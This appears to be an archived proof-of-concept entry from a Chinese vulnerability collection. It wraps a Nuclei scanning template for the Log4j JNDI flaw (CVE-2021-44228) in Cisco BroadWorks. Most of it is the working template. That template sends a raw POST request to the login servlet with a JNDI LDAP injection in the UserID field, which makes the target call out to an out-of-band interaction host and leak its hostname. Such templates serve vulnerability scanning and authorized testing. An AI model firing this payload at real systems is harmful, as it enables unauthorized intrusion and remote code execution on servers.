---
title: 'cisco-broadworks-log4j-rce: Cisco BroadWorks - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Cisco BroadWorks
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-broadworks-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/L5DvQFbJ_4k3WDQvtQbGHCOjWMz7QtsxFNjJRM7zzWC_yTiRDsgJxFaWzvH8AMBc0zJnlhgQzbmh1S4AszX8-8wvpAIMbn2OzG7zVW6hVoJQrpHLuKUC1He-igBizx6Mz54
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-broadworks-log4j-rce.yaml
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://pentest-tools.com/vulnerabilities-exploits/cisco-broadworks-remote-code-execution-apache-log4j_22828
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://blog.talosintelligence.com/apache-log4j-rce-vulnerability/
- https://bst.cisco.com/quickview/bug/CSCwa47315
- https://www.cisco.com/c/en/us/support/docs/contact-center/unified-contact-center-enterprise/217602-understand-the-impact-of-apache-log4j-vu.html
---

# cisco-broadworks-log4j-rce: Cisco BroadWorks - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/L5DvQFbJ_4k3WDQvtQbGHCOjWMz7QtsxFNjJRM7zzWC_yTiRDsgJxFaWzvH8AMBc0zJnlhgQzbmh1S4AszX8-8wvpAIMbn2OzG7zVW6hVoJQrpHLuKUC1He-igBizx6Mz54) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cisco BroadWorks
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cisco BroadWorks is susceptible to Log4j JNDI remote code execution. Cisco BroadWorks is an enterprise-grade calling and collaboration platform delivering unmatched performance, security and scale.

## PoC

```yaml
id: cisco-broadworks-log4j-rce

info:
  name: Cisco BroadWorks - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Cisco BroadWorks is susceptible to Log4j JNDI remote code execution. Cisco BroadWorks is an enterprise-grade calling and collaboration platform delivering unmatched performance, security and scale.
  reference:
    - https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
    fofa-query: "Cisco BroadWorks"
  tags: cve,cve2021,rce,jndi,log4j,cisco,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /commpilot/servlet/Login HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded

        domain={{str}}.com&UserID=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&EnteredUserID=a&Password=a

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4b0a004830460221009e8ab12778c0578a9a056cc71ea3d8ddf3f37fd6ff93b7f5e32d37be25286d6f022100f67686bda13326beeaf52cac5b35b66e7269e34bf1266256c26f50e4fe8356c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cisco-broadworks-log4j-rce-cisco-broadworks-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_cisco-broadworks-log4j-rce-cisco-broadworks-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-broadworks-log4j-rce.yaml
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://pentest-tools.com/vulnerabilities-exploits/cisco-broadworks-remote-code-execution-apache-log4j_22828
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://blog.talosintelligence.com/apache-log4j-rce-vulnerability/
- https://bst.cisco.com/quickview/bug/CSCwa47315
- https://www.cisco.com/c/en/us/support/docs/contact-center/unified-contact-center-enterprise/217602-understand-the-impact-of-apache-log4j-vu.html
